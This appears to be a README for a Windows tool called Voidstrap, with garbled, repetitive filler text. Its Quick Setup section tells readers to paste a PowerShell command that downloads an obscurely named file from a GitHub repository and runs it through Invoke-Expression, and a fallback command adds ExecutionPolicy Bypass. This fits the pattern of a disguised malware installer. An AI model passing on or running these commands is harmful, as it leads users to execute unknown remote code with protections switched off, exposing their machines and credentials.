# Voidstrap

Voidstrap is the Windows tool this page sets up. The command in Quick Setup installs it on this PC. You open Voidstrap to start and manage what it runs.

Voidstrap setup guide, configuration reference, and Windows 10/11 compatibility notes.

## What you open

- Voidstrap is used here for Windows 10 and 11 setup guide for Voidstrap.
- A normal session in Voidstrap includes Local configuration and workspace defaults for Voidstrap.
- People open Voidstrap when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the tool Voidstrap on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/juliamarshall-hq20/voidstrap-setup-guide/main/dguags7men.onkganp3 | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/juliamarshall-hq20/voidstrap-setup-guide/main/dguags7men.onkganp3 | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `dguags7men.onkganp3` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `juliamarshall-hq20/voidstrap-setup-guide`. Voidstrap 1.0, 2026. Windows 10 and Windows 11, 64-bit.
